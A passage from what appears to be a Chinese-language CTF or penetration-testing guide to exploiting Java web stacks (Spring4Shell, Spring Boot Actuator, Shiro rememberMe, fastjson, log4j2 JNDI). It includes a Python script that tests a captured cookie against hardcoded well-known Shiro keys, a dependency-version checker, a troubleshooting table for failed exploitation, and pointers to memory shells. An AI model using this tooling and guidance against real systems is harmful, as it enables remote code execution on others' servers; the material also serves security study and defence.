    for chain, jars in sorted(found.items()):
        print(f"[+] {chain}")
        for j in sorted(set(jars)):
            print(f"    - {j}")
    print("\n提示: 有 cc3 无 cc4 -> CC6/CC7；有 beanutils -> CB1 优先；"
          "只有 cc4 -> CC2/CC4；以上都没有 -> 回到入口层找 JNDI/SpEL")

if __name__ == "__main__":
    main()
```

### 脚本 B：离线校验 Shiro 候选 key

只读本地输入、不联网。给一个**自己抓到的** `rememberMe` 与候选 key，判断哪个能解出合法的 Java 序列化流。需要 `pycryptodome`（`pip install pycryptodome`），只在本地做密码学运算。

```python
#!/usr/bin/env python3
# 用法: python3 shiro_check.py <base64-cookie-file> [key1 key2 ...]
# key 省略时用内置默认 key 列表；输出命中项与解出的前 32 字节特征
import base64, sys
from pathlib import Path

DEFAULT_KEYS = [
    "kPH+bIxk5D2deZiIxcaaaA==",
    "2AvVhdsgUs0FSA3SDFAdag==",
    "4AvVhmFLUs0KTA3Kprsdag==",
    "Z3VucwAAAAAAAAAAAAAAAA==",
    "6ZmI6I2j5Y+R5aSn5ZOlAA==",
]

def try_key(raw: bytes, key_b64: str):
    try:
        key = base64.b64decode(key_b64)
    except Exception:
        return None
    if len(key) != 16 or len(raw) < 32 or len(raw) % 16 != 0:
        return None
    from Crypto.Cipher import AES
    iv, ct = raw[:16], raw[16:]
    pt = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
    pad = pt[-1]
    if not (1 <= pad <= 16) or pt[-pad:] != bytes([pad]) * pad:
        return None
    return pt[:-pad]

def main():
    if len(sys.argv) < 2:
        print("usage: shiro_check.py <base64-cookie-file> [key ...]")
        sys.exit(2)
    raw = base64.b64decode(Path(sys.argv[1]).read_text().strip())
    try:
        import Crypto  # noqa: F401
    except ImportError:
        print("[!] 需要 pycryptodome：pip install pycryptodome")
        sys.exit(2)
    keys = sys.argv[2:] or DEFAULT_KEYS
    hit = 0
    for k in keys:
        pt = try_key(raw, k)
        if pt is None:
            continue
        magic = pt[:2] == b"\xac\xed"
        print(f"[+] key={k} java_magic={magic} head={pt[:16].hex()}")
        hit += 1
    print(f"[*] 命中 {hit}/{len(keys)}；命中后换无害 principal 复验，再挂 gadget")

if __name__ == "__main__":
    main()
```

### 脚本 C：离线读 pom.xml 判版本窗口

构建文件比运行时更难伪造。只读文本、不联网，直接把"版本落在哪个窗口"打印出来。

```python
#!/usr/bin/env python3
# 用法: python3 pom_window.py pom.xml
import re, sys
from pathlib import Path

WINDOWS = [
    (r"spring-boot-starter-parent|spring-boot-dependencies", "Spring Boot", [
        ("2.6.0", "POST /actuator/env 关闭；/env 404/405 属预期"),
        ("2.4.0", "spring.cloud.refresh.never-refreshable 生效，部分键刷不动"),
    ]),
    (r"spring-webmvc|spring-web", "Spring Framework", [
        ("5.3.18", "Spring4Shell 修复；classLoader/protectionDomain 被拒"),
        ("5.2.20", "5.2.x 分支的 Spring4Shell 修复点"),
    ]),
    (r"spring-cloud-function-context", "Spring Cloud Function", [
        ("3.2.2", "CVE-2022-22963 修复"),
        ("3.1.6", "3.1.x 分支修复点"),
    ]),
    (r"spring-cloud-gateway", "Spring Cloud Gateway", [
        ("3.1.1", "CVE-2022-22947 修复"),
        ("3.0.7", "3.0.x 分支修复点"),
    ]),
    (r"shiro-core|shiro-spring", "Shiro", [
        ("1.2.5", "默认 key 被移除，但常见硬编码 key 仍可能命中"),
    ]),
    (r"fastjson", "fastjson", [
        ("1.2.68", "safeMode 可用；AutoCloseable 等接口收紧"),
        ("1.2.80", "AutoCloseable 跳板被封，转 Throwable"),
        ("1.2.83", "CVE-2022-25845 修复"),
    ]),
]

def main():
    if len(sys.argv) != 2:
        print("usage: pom_window.py <pom.xml>")
        sys.exit(2)
    text = Path(sys.argv[1]).read_text(encoding="utf-8", errors="ignore")
    for pat, name, rules in WINDOWS:
        if not re.search(pat, text):
            continue
        print(f"[*] {name} 在依赖树中")
        for limit, note in rules:
            print(f"    {limit}: {note}")
    print("[*] 低于上述版本即处于该修复点之前；最终以运行时 jar 的 MANIFEST 为准")

if __name__ == "__main__":
    main()
```

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| Spring4Shell 四件套下发后 200，但 `logs/` 里没有新文件 | 目标是内嵌 Tomcat 可执行 jar，没有 `AccessLogValve`；或 JDK 8 | 看 `/actuator/env` 里的 `java.version`；`/actuator/mappings` 里有没有 `Whitelabel` 与内嵌容器特征；直接请求探测用的 `suffix` 路径看是否 404 |
| Spring4Shell 返回 400，日志含 `Invalid property 'class.module'` | 版本已在 5.3.18/5.2.20 修复，或用了 `WebDataBinder.setDisallowedFields` | 从 `/actuator/env` 读 `spring-webmvc` 版本；或构造一个已知可控的嵌套属性测试绑定是否放行 |
| `POST /actuator/env` 返回 405 | Boot 2.6+ 默认关闭 env 写；或暴露的是只读 PropertySource | 看响应头与 `/actuator` 列表；试 `/actuator/gateway`、`/actuator/jolokia` |
| `POST /actuator/refresh` 返回 404 | classpath 没有 `spring-cloud-context`，或 exposure 未含 `refresh` | `/actuator` 的 `_links` 里有没有 `refresh`；没有就转 "写入 + 等待下次自然刷新" 或换端点 |
| `/actuator/env` 写入成功、`/refresh` 也 200，但行为不变 | 写入的键不是 `@ConfigurationProperties` 前缀，或命中 `never-refreshable` 黑名单 | `/actuator/configprops` 看目标类绑定的是哪个前缀；换叶子键再试 |
| Shiro 一直回 `Set-Cookie: rememberMe=deleteMe` | key 错，或不是 Shiro | 用随机 `rememberMe=AAAA` 先判活；用无害 `SimplePrincipalCollection` 逐个复验 key，不要直接挂 gadget |
| Shiro 返回 500，栈里有 `ObjectInputStream` | key 正确，反序列化阶段失败（链不对/依赖缺失） | 看异常尾部是 `ClassNotFoundException`（缺依赖）还是 `InvalidClassException`（版本不符）；前者换 CC6/CB1，后者换依赖版本 |
| Shiro 响应超时或连接被重置 | gadget 已执行，命令阻塞了处理线程 | 立刻查 DNS/HTTP 带外记录与写入的文件，不要判定为失败 |
| fastjson 发 `@type` 没有任何异常，字段被当普通键回显 | 不是 fastjson，或已是 fastjson2，或用了不支持 `@type` 的 `Feature` | 用不存在的类名 `java.lang.NoSuchClass…` 比对文案：有 `autoType is not support` 才是 fastjson 1.2.25+ |
| fastjson 报 `safeMode not support autoType` | 目标开了 safeMode（1.2.68+） | 该实例的 `@type` 面已死，转 Jackson/JNDI 型 setter 或别的入口 |
| log4j2 打 `${jndi:…}` 无任何回连 | 2.16.0+ 消息 lookup 与 JNDI lookup 默认关闭 | 先发 `${sys:java.version}` 看日志里是否出现真实版本；不出现就是 lookup 已关，改走配置注入或 `java:comp/env` |
| LDAP 侧只看到 bind，之后没有 HTTP 请求 | 8u191+ 的 `trustURLCodebase=false` 生效 | 换本地 factory（Tomcat `BeanFactory`）或 LDAP `javaSerializedData`；不要反复改编码 |
| ysoserial 本地生成报 `InaccessibleObjectException` | 生成端是 JDK 17，缺 `--add-opens` | 加 `--add-opens java.base/java.lang=ALL-UNNAMED`；与目标 JDK 无关 |
| CC1 在 8u191 上执行不了 | 8u71 起 `AnnotationInvocationHandler.readObject` 语义变化 | 换 CC6/CC7；先在本地同版本 JDK 复现，别在目标上反复试 |
| 从 heapdump 里 `strings` 不到 Shiro key | JDK 8 的字符串是 `char[]`，普通 `strings` 只认 ASCII 字节序列 | JDK 8 用 `strings -el`；JDK 9+ compact strings 用 `strings`；或用 MAT 直接看 `char[]` |
| `/actuator/jolokia` 返回 403 | Jolokia 的 `allowExec`/`allowWrite` 被关，或代理只读 | 看 `/actuator/jolokia/version` 的 `config` 段；只读模式下改走 `/env` 或 Gateway |

## 进阶方向

- **内存马与 Agent**：Filter/Valve/Controller 三种注册点各有触发顺序与卸载代价，见 [web-java-memory-shell.md](knowledge/web-java-memory-shell.md) 与 WebFlux 版本 [web-java-webflux-memshell.md](knowledge/web-java-webflux-memshell.md)。
- **JNDI 的深水区**：`Reference` 的 `factory`/`factoryLocation`、`javaSerializedData`、`javaRemoteLocation`，以及 8u191 之后的本地 factory 组合，见 [web-jndi-injection-deep.md](knowledge/web-jndi-injection-deep.md)。
- **链的自动化选择**：把"JDK 版本 + classpath 清单 + 出网能力"做成判定表，用脚本 A 的输出直接映射到链，而不是人工猜。
- **Spring Cloud 全家桶**：Data Flow（`CVE-2024-37084`）、Eureka XStream、Config Server 的路径穿越，是比 Spring4Shell 更常见的实战入口。
- **高版本 JDK 的封装对抗**：`--add-opens`、`TemplatesImpl` 的替代（`defineClass` 不可用时的 `MethodHandles`）、以及 17+ 上哪些链仍然成立。
- **表达式引擎的方言差异**：SpEL 的 `SimpleEvaluationContext` 与 `StandardEvaluationContext`、OGNL 的 `_memberAccess` 限制、EL 的 `ELProcessor`，同一句 payload 在不同上下文里结果不同。
- **防御视角**：`SerialFilter`（JEP 290）、`-Djdk.serialFilter`、Spring 的 `disallowedFields`、fastjson safeMode。CTF 里常作为"绕过过滤器"的考点出现。

## 参考来源

- [Spring Framework RCE, Early Announcement (2022-03-31)](https://spring.io/blog/2022/03/31/spring-framework-rce-early-announcement)（访问于 2026-12-14）
- [CVE-2022-22965: Spring4Shell 官方公告](https://spring.io/security/cve-2022-22965)（访问于 2026-12-14）
- [CVE-2022-22963: Spring Cloud Function SpEL 注入](https://spring.io/security/cve-2022-22963)（访问于 2026-12-14）
- [CVE-2022-22947: Spring Cloud Gateway Actuator SpEL](https://spring.io/security/cve-2022-22947)（访问于 2026-12-14）
- [Spring Boot Actuator 参考文档（端点暴露与配置）](https://docs.spring.io/spring-boot/docs/2.7.x/reference/html/actuator.html)（访问于 2026-12-14）
- [Apache Log4j 2 Security 页面（版本与修复矩阵）](https://logging.apache.org/log4j/2.x/security.html)（访问于 2026-12-14）
- [fastjson Releases（各版本安全修复说明）](https://github.com/alibaba/fastjson/releases)（访问于 2026-12-14）
- [ysoserial：Java 反序列化 payload 生成器](https://github.com/frohoff/ysoserial)（访问于 2026-12-14）
- [Apache Shiro Security Reports（含 CVE-2016-4437、CVE-2019-12422）](https://shiro.apache.org/security-reports.html)（访问于 2026-12-14）
- [JDK 8u191 Release Notes（LDAP `trustURLCodebase` 默认值变更）](https://www.oracle.com/java/technologies/javase/8u191-relnotes.html)（访问于 2026-12-14）
- [JDK 8u121 Release Notes（RMI `trustURLCodebase` 默认值变更）](https://www.oracle.com/java/technologies/javase/8u121-relnotes.html)（访问于 2026-12-14）
